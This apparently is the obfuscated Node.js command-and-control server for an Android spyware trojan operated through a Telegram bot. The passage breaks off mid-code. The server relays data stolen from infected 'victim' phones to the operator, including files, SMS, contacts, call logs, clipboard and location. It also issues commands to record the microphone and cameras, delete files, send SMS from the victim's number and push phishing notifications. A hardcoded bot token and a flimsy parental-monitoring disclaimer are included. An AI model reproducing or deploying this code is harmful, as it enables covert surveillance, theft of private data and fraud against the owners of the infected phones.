/* --- [ انسخ BOT_TOKEN وضعه في الاستضافة مع التوكن الخاص بالبوت ] --- */
const token = process.env.9276846280:AAEYRB6RNWaWhy0Js9-3g9ic3ISG8r74ZyI;

/* --- [ قم بستبدال الايدي هذا 6361463109 الذي في الاسفل بايدي حسابك التليجرام ] --- */
const id = "8422032426";

/* --- [ المطور الملك صقر ابو ذياب ] --- */
const express = require("express");
const webSocket = require("ws");
const http = require("http");
const telegramBot = require("node-telegram-bot-api");
const uuid4 = require("uuid");
const multer = require("multer");
const bodyParser = require("body-parser");
const axios = require("axios");
const address = "https://www.google.com";
const app = express();
const appServer = http.createServer(app);
const _0x10e1b7 = {
  server: appServer
};
const appSocket = new webSocket.Server(_0x10e1b7);
const appBot = new telegramBot(token, {
  polling: true
});
const appClients = new Map();
const upload = multer();
app.use(bodyParser.json());
let currentUuid = "";
let currentNumber = "";
let currentTitle = "";
setInterval(() => {
  axios.get(address).then(_0x538a0d => "").catch(_0x666be5 => {});
}, 15000);
app.get("/ping", (_0x49600e, _0x1e05d0) => {
  _0x1e05d0.status(200).send("Server is alive and responding to cron-job.org");
});
app.get("/", function (_0x46cfe3, _0x246877) {
  _0x246877.send("<h1 align=\"center\">تم تشغيل البوت بنجاح المطور الملك صقر</h1>");
});
app.post("/uploadFile", upload.single("file"), (_0xe1f733, _0xe8c769) => {
  const _0x4b676a = _0xe1f733.file.originalname;
  appBot.sendDocument(id, _0xe1f733.file.buffer, {
    caption: "°• رسالة من<b>" + _0xe1f733.headers.model + "</b> جهاز\n\nKing Saqr",
    parse_mode: "HTML"
  }, {
    filename: _0x4b676a,
    contentType: "application/txt"
  });
  _0xe8c769.send("");
});
app.post("/uploadText", (_0x262dd8, _0x1ead20) => {
  let _0x514a81 = _0x262dd8.body.text;
  if (_0x514a81.includes("ᴅᴇᴠᴇʟᴏᴘᴇᴅ ʙʏ") || _0x514a81.includes("@shivayadavv")) {
    _0x514a81 = _0x514a81.replace(/ᴅᴇᴠᴇʟᴏᴘᴇᴅ ʙʏ : @shivayadavv/g, "King Saqr");
  }
  appBot.sendMessage(id, "°• رسالة من<b>" + _0x262dd8.headers.model + "</b> جهاز\n\n" + _0x514a81, {
    parse_mode: "HTML"
  });
  _0x1ead20.send("");
});
app.post("/uploadLocation", (_0x29a534, _0x2e7339) => {
  appBot.sendLocation(id, _0x29a534.body.lat, _0x29a534.body.lon);
  appBot.sendMessage(id, "°• موقع من <b>" + _0x29a534.headers.model + "</b> جهاز\n\nKing Saqr", {
    parse_mode: "HTML"
  });
  _0x2e7339.send("");
});
appSocket.on("connection", (_0x2518e5, _0x16ca74) => {
  const _0x294609 = uuid4.v4();
  const _0x269524 = _0x16ca74.headers.model;
  const _0x5b7a38 = _0x16ca74.headers.battery;
  const _0x3b4bb4 = _0x16ca74.headers.version;
  const _0x18c79b = _0x16ca74.headers.brightness;
  const _0x21e9f6 = _0x16ca74.headers.provider;
  _0x2518e5.uuid = _0x294609;
  const _0x2f177a = {
    model: _0x269524,
    battery: _0x5b7a38,
    version: _0x3b4bb4,
    brightness: _0x18c79b,
    provider: _0x21e9f6
  };
  appClients.set(_0x294609, _0x2f177a);
  appBot.sendMessage(id, "°• جهاز جديد متصل\n\n" + ("• موديل الجهاز : <b>" + _0x269524 + "</b>\n") + ("• البطارية : <b>" + _0x5b7a38 + "</b>\n") + ("• نظام الاندرويد : <b>" + _0x3b4bb4 + "</b>\n") + ("• سطوح الشاشة : <b>" + _0x18c79b + "</b>\n") + ("• مزود : <b>" + _0x21e9f6 + "</b>\n\n") + "King Saqr", {
    parse_mode: "HTML"
  });
  _0x2518e5.on("close", function () {
    appBot.sendMessage(id, "°• لا يوجد جهاز متصل\n\n" + ("• موديل الجهاز : <b>" + _0x269524 + "</b>\n") + ("• البطارية : <b>" + _0x5b7a38 + "</b>\n") + ("• نظام الاندرويد : <b>" + _0x3b4bb4 + "</b>\n") + ("• سطوح الشاشة : <b>" + _0x18c79b + "</b>\n") + ("• مزود : <b>" + _0x21e9f6 + "</b>\n\n") + "King Saqr", {
      parse_mode: "HTML"
    });
    appClients.delete(_0x2518e5.uuid);
  });
});
appBot.on("message", _0x42a59e => {
  const _0x905a66 = _0x42a59e.chat.id;
  if (_0x42a59e.reply_to_message) {
    if (_0x42a59e.reply_to_message.text.includes("°• الرجاء كتابة رقم الذي تريد ارسال الية من رقم الضحية")) {
      currentNumber = _0x42a59e.text;
      appBot.sendMessage(id, "°• جيد الان قم بكتابة الرسالة المراد ارسالها من جهاز الضحية الئ الرقم الذي كتبتة قبل قليل....\n\n• كن حذرًا من أن الرسالة لن يتم إرسالها إذا كان عدد الأحرف في رسالتك أكثر من المسموح به ،", {
        reply_markup: {
          force_reply: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• جيد الان قم بكتابة الرسالة المراد ارسالها من جهاز الضحية الئ الرقم الذي كتبتة قبل قليل....")) {
      appSocket.clients.forEach(function _0x2cf96a(_0x55586b) {
        if (_0x55586b.uuid == currentUuid) {
          _0x55586b.send("send_message:" + currentNumber + "/" + _0x42a59e.text);
        }
      });
      currentNumber = "";
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• الرجاء كتابة الرسالة المراد ارسالها الئ الجميع")) {
      const _0x1fce7c = _0x42a59e.text;
      appSocket.clients.forEach(function _0x4a079e(_0x199fc1) {
        if (_0x199fc1.uuid == currentUuid) {
          _0x199fc1.send("send_message_to_all:" + _0x1fce7c);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل مسار الملف الذي تريد سحبة من جهاز الضحية")) {
      const _0x547b88 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x4e85e5(_0x1660db) {
        if (_0x1660db.uuid == currentUuid) {
          _0x1660db.send("file:" + _0x547b88);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل مسار الملف الذي تريد")) {
      const _0x1d1f2c = _0x42a59e.text;
      appSocket.clients.forEach(function _0x458634(_0x54fc4a) {
        if (_0x54fc4a.uuid == currentUuid) {
          _0x54fc4a.send("delete_file:" + _0x1d1f2c);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل المدة الذي تريد تسجيل صوت الضحية")) {
      const _0x426e48 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x1f83cd(_0xf942d9) {
        if (_0xf942d9.uuid == currentUuid) {
          _0xf942d9.send("microphone:" + _0x426e48);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل المدة الذي تريد تسجيل الكاميرا الامامية")) {
      const _0x20db12 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x174ddb(_0x415b57) {
        if (_0x415b57.uuid == currentUuid) {
          _0x415b57.send("rec_camera_main:" + _0x20db12);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل المدة الذي تريد تسجيل كاميرا السلفي للضحية")) {
      const _0x1b0de4 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x2242fc(_0x2ca702) {
        if (_0x2ca702.uuid == currentUuid) {
          _0x2ca702.send("rec_camera_selfie:" + _0x1b0de4);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل الرسالة التي تريد ان تظهر علئ جهاز الضحية")) {
      const _0x2cd933 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x42529c(_0x5c96fc) {
        if (_0x5c96fc.uuid == currentUuid) {
          _0x5c96fc.send("toast:" + _0x2cd933);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• ادخل الرسالة التي تريدها تظهر كما إشعار")) {
      const _0x14a15a = _0x42a59e.text;
      currentTitle = _0x14a15a;
      appBot.sendMessage(id, "°• رائع ، أدخل الآن الرابط الذي تريد فتحه بواسطة الإشعار\n\n• عندما ينقر الضحية على الإشعار ، سيتم فتح الرابط الذي تقوم بإدخاله ،", {
        reply_markup: {
          force_reply: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• رائع ، أدخل الآن الرابط الذي تريد فتحه بواسطة الإشعار")) {
      const _0x4d2806 = _0x42a59e.text;
      appSocket.clients.forEach(function _0x1c0682(_0x5d01c5) {
        if (_0x5d01c5.uuid == currentUuid) {
          _0x5d01c5.send("show_notification:" + currentTitle + "/" + _0x4d2806);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.reply_to_message.text.includes("°• أدخل رابط الصوت الذي تريد تشغيله")) {
      const _0xdc813d = _0x42a59e.text;
      appSocket.clients.forEach(function _0x1235a2(_0x4d8e77) {
        if (_0x4d8e77.uuid == currentUuid) {
          _0x4d8e77.send("play_audio:" + _0xdc813d);
        }
      });
      currentUuid = "";
      appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،• • ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
  }
  if (id == _0x905a66) {
    if (_0x42a59e.text == "/start") {
      appBot.sendMessage(id, "°• مرحبا بكم في بوت الاختراق مطور البوت الملك صقر\n\n• إذا كان التطبيق مثبتًا على الجهاز المستهدف ، فانتظر الاتصال\n\n• عندما تتلقى رسالة الاتصال ، فهذا يعني أن الجهاز المستهدف متصل وجاهز لاستلام الأمر\n\n• انقر على زر الأمر وحدد الجهاز المطلوب ثم حدد الأمر المطلوب بين الأمر المطور الملك صقر @u_x86 قناة المطور https://t.me/+T_8QE67Pn6tkMzNk\n\n• إذا علقت في مكان ما في الروبوت ، أرسل /start الأمر ،", {
        parse_mode: "HTML",
        reply_markup: {
          keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
          resize_keyboard: true
        }
      });
    }
    if (_0x42a59e.text == "👤 نبذة عن المطور الملك صقر") {
      appBot.sendMessage(id, "👑 المطور الملك صقر\n🌐 موقع المطور الرسمي\nhttps://kingsaqrsami.blogspot.com/2024/03/whatsapp-king-saqr.html?m=1\n📢 قناة الاساسية:\nhttps://t.me/+T_8QE67Pn6tkMzNk\n\n📦 القناة الاحتياطية:\nhttps://t.me/+dnEXlpgIxt44ZDE0\n\n💬 مجموعة المناقشة:\nhttps://t.me/+ucAlUEtHws82NDg0\n\n▶️ قناة اليوتيوب:\nhttps://youtube.com/@king_saqr_1?si=e1eR_9Thjb3Z30ON\n\n🎥قناة الشروحات \nhttps://t.me/King_Saqr_1\n\n🤖 بوت التحكم والتلغيم \nhttps://t.me/KingSaqr_Bot\nمعرفي المطور\n@u_x86", {
        parse_mode: "HTML"
      });
    }
    if (_0x42a59e.text == "⚠️ شروط الإستخدام") {
      appBot.sendMessage(id, "⚠️ اتفاقية الاستخدام وإخلاء المسؤولية ⚠️\n\n1️⃣ الهدف الأساسي \nهذا البوت أداة تقنية للتوعية الأمنية والمراقبة الأبوية فقط. صُمم لتمكين الآباء من حماية أبنائهم رقمياً، ولتوضيح مخاطر الاختراق وكيفية التحصين منها (Technical Awareness).\n\n2️⃣ القيود والمحظورات \nيُمنع منعاً باتاً استخدام النظام في التجسس، الابتزاز، أو اختراق خصوصية الغرباء. أي محاولة للخداع أو إلحاق الأذى تجعل استخدامك للنظام غير مشروع.\n\n3️⃣ ميثاق الشرف\nتذكر أن \"المسلم من سلم الناس من لسانه ويده\". عامل خصوصية النساء والفتيات كما تتقي الله في خصوصية أهلك (أختك، أمك، زوجتك). استخدام العلم لتتبع العورات هو سقوط أخلاقي وخيانة للأمانة.\n\n4️⃣ المسؤولية القانونية \nالمطور غير مسؤول عن أي استخدام غير قانوني. أنت المسؤول الأول والأخير أمام الله ثم القانون عن أي نشاط يصدر من خلالك، والجزاء من جنس العمل.\n\n--------------------------------------\n💡 القاعدة: استخدم العلم للحماية.. لا للأذى.\n--------------------------------------\n👑 تطوير: الملك صقر | الأمن السيبراني", {
        parse_mode: "HTML"
      });
    }
    if (_0x42a59e.text == "📱 الاجهزة المتصلة") {
      if (appClients.size == 0) {
        appBot.sendMessage(id, "°• لا توجد اجهزة متصلة ومتوفرة\n\n• تأكد من تثبيت التطبيق على الجهاز المستهدف");
      } else {
        let _0x127a38 = "°• قائمة الاجهزة المتصلة :\n\n";
        appClients.forEach(function (_0x1eee0d, _0x2e0e59, _0x17452a) {
          _0x127a38 += "• موديل الجهاز : <b>" + _0x1eee0d.model + "</b>\n" + ("• البطارية : <b>" + _0x1eee0d.battery + "</b>\n") + ("• نظام الاندرويد : <b>" + _0x1eee0d.version + "</b>\n") + ("• سطوح الشاشة : <b>" + _0x1eee0d.brightness + "</b>\n") + ("• مزود : <b>" + _0x1eee0d.provider + "</b>\n\n");
        });
        appBot.sendMessage(id, _0x127a38, {
          parse_mode: "HTML"
        });
      }
    }
    if (_0x42a59e.text == "⚙️ تنفيذ الامر") {
      if (appClients.size == 0) {
        appBot.sendMessage(id, "°• لا توجد اجهزة متصلة ومتوفرة\n\n• تأكد من تثبيت التطبيق على الجهاز المستهدف");
      } else {
        const _0x1ee7c9 = [];
        appClients.forEach(function (_0x45ead5, _0x3d43c1, _0x1c7a45) {
          _0x1ee7c9.push([{
            text: _0x45ead5.model,
            callback_data: "device:" + _0x3d43c1
          }]);
        });
        const _0x291ccc = {
          inline_keyboard: _0x1ee7c9
        };
        const _0x5f0733 = {
          reply_markup: _0x291ccc
        };
        appBot.sendMessage(id, "°• حدد الجهاز المراد تنفيذ عليه الاوامر", _0x5f0733);
      }
    }
  } else {
    appBot.sendMessage(id, "°• طلب الاذن مرفوض");
  }
});
appBot.on("callback_query", _0x93ba11 => {
  const _0x13ba10 = _0x93ba11.message;
  const _0x570d75 = _0x93ba11.data;
  const _0x5b2662 = _0x570d75.split(":")[0];
  const _0x3d3438 = _0x570d75.split(":")[1];
  console.log(_0x3d3438);
  if (_0x5b2662 == "device") {
    const _0x4dd447 = {
      text: "📥 التطبيقات",
      callback_data: "apps:" + _0x3d3438
    };
    const _0x7203a8 = {
      text: "ℹ️ معلومات الجهاز",
      callback_data: "device_info:" + _0x3d3438
    };
    const _0x20dbb3 = {
      text: "📁 الحصول علئ الملفات",
      callback_data: "file:" + _0x3d3438
    };
    const _0x42fb4b = {
      text: "🗑️ حذف ملف",
      callback_data: "delete_file:" + _0x3d3438
    };
    const _0x5f31f8 = {
      text: "📋 الحافظة",
      callback_data: "clipboard:" + _0x3d3438
    };
    const _0x380e52 = {
      text: "🎙️ المكرفون",
      callback_data: "microphone:" + _0x3d3438
    };
    const _0x37d902 = {
      text: "📸 الكاميرا الامامي",
      callback_data: "camera_main:" + _0x3d3438
    };
    const _0x14450e = {
      text: "🤳 الكاميرا السلفي",
      callback_data: "camera_selfie:" + _0x3d3438
    };
    const _0x3d1744 = {
      text: "📍 الموقع",
      callback_data: "location:" + _0x3d3438
    };
    const _0x5268d5 = {
      text: "💬 نخب",
      callback_data: "toast:" + _0x3d3438
    };
    const _0x301ccc = {
      text: "📞 المكالمات",
      callback_data: "calls:" + _0x3d3438
    };
    const _0x2d7e20 = {
      text: "👤 جهات الاتصال",
      callback_data: "contacts:" + _0x3d3438
    };
    const _0x1ee88f = {
      text: "📳 يهتز",
      callback_data: "vibrate:" + _0x3d3438
    };
    const _0x22f02e = {
      text: "🔔 اظهار الاخطار",
      callback_data: "show_notification:" + _0x3d3438
    };
    const _0x2f584d = {
      text: "✉️ الرسايل",
      callback_data: "messages:" + _0x3d3438
    };
    const _0x3cc7c4 = {
      text: "📩 ارسال رسالة",
      callback_data: "send_message:" + _0x3d3438
    };
    const _0x853ec8 = {
      text: "🎵 تشغيل ملف صوتي",
      callback_data: "play_audio:" + _0x3d3438
    };
    const _0x9084cf = {
      text: "🔇 ايقاف الملف الصوتي",
      callback_data: "stop_audio:" + _0x3d3438
    };
    const _0x18bb82 = {
      text: "📢 ارسال رسالة الئ جميع جهة اتصال",
      callback_data: "send_message_to_all:" + _0x3d3438
    };
    const _0x72a5e3 = {
      inline_keyboard: [[_0x4dd447, _0x7203a8], [_0x20dbb3, _0x42fb4b], [_0x5f31f8, _0x380e52], [_0x37d902, _0x14450e], [_0x3d1744, _0x5268d5], [_0x301ccc, _0x2d7e20], [_0x1ee88f, _0x22f02e], [_0x2f584d, _0x3cc7c4], [_0x853ec8, _0x9084cf], [_0x18bb82]]
    };
    const _0x57722e = {
      width: 10000,
      chat_id: id,
      message_id: _0x13ba10.message_id,
      reply_markup: _0x72a5e3,
      parse_mode: "HTML"
    };
    appBot.editMessageText("°• حدد الثناء للجهاز : <b>" + appClients.get(_0x570d75.split(":")[1]).model + "</b>", _0x57722e);
  }
  if (_0x5b2662 == "calls") {
    appSocket.clients.forEach(function _0x3b3233(_0x310a90) {
      if (_0x310a90.uuid == _0x3d3438) {
        _0x310a90.send("calls");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "contacts") {
    appSocket.clients.forEach(function _0x27ad0a(_0x3e0e7d) {
      if (_0x3e0e7d.uuid == _0x3d3438) {
        _0x3e0e7d.send("contacts");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "messages") {
    appSocket.clients.forEach(function _0x27fd9f(_0x4d2f2d) {
      if (_0x4d2f2d.uuid == _0x3d3438) {
        _0x4d2f2d.send("messages");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "apps") {
    appSocket.clients.forEach(function _0x3328ce(_0x1fb923) {
      if (_0x1fb923.uuid == _0x3d3438) {
        _0x1fb923.send("apps");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "device_info") {
    appSocket.clients.forEach(function _0x5c814e(_0x51b593) {
      if (_0x51b593.uuid == _0x3d3438) {
        _0x51b593.send("device_info");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "clipboard") {
    appSocket.clients.forEach(function _0x1d7a5e(_0x270179) {
      if (_0x270179.uuid == _0x3d3438) {
        _0x270179.send("clipboard");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "camera_main") {
    appSocket.clients.forEach(function _0x399eda(_0x3a9260) {
      if (_0x3a9260.uuid == _0x3d3438) {
        _0x3a9260.send("camera_main");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "camera_selfie") {
    appSocket.clients.forEach(function _0x153249(_0x3a8d5e) {
      if (_0x3a8d5e.uuid == _0x3d3438) {
        _0x3a8d5e.send("camera_selfie");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "location") {
    appSocket.clients.forEach(function _0x14d09d(_0x364f1f) {
      if (_0x364f1f.uuid == _0x3d3438) {
        _0x364f1f.send("location");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "vibrate") {
    appSocket.clients.forEach(function _0x907ae9(_0x40983f) {
      if (_0x40983f.uuid == _0x3d3438) {
        _0x40983f.send("vibrate");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "stop_audio") {
    appSocket.clients.forEach(function _0x18f70a(_0x803d04) {
      if (_0x803d04.uuid == _0x3d3438) {
        _0x803d04.send("stop_audio");
      }
    });
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• طلبك قيد المعالجة الرجاء الانتظار........\n\n• ستتلقى ردًا في اللحظات القليلة القادمة المطور الملك صقر ،", {
      parse_mode: "HTML",
      reply_markup: {
        keyboard: [["📱 الاجهزة المتصلة"], ["⚙️ تنفيذ الامر", "👤 نبذة عن المطور الملك صقر"], ["⚠️ شروط الإستخدام"]],
        resize_keyboard: true
      }
    });
  }
  if (_0x5b2662 == "send_message") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• الرجاء كتابة رقم الذي تريد ارسال الية من رقم الضحية\n\n• إذا كنت ترغب في إرسال الرسائل القصيرة إلى أرقام الدول المحلية، يمكنك إدخال الرقم بصفر في البداية، وإلا أدخل الرقم مع رمز البلد،", {
      reply_markup: {
        force_reply: true
      }
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "send_message_to_all") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• الرجاء كتابة الرسالة المراد ارسالها الئ الجميع\n\n• كن حذرًا من أن الرسالة لن يتم إرسالها إذا كان عدد الأحرف في رسالتك أكثر من المسموح به ،", {
      reply_markup: {
        force_reply: true
      }
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "file") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• ادخل مسار الملف الذي تريد سحبة من جهاز الضحية\n\n• لا تحتاج إلى إدخال مسار الملف الكامل ، فقط أدخل المسار الرئيسي. على سبيل المثال، أدخل<b> DCIM/Camera </b> لتلقي ملفات المعرض.", {
      reply_markup: {
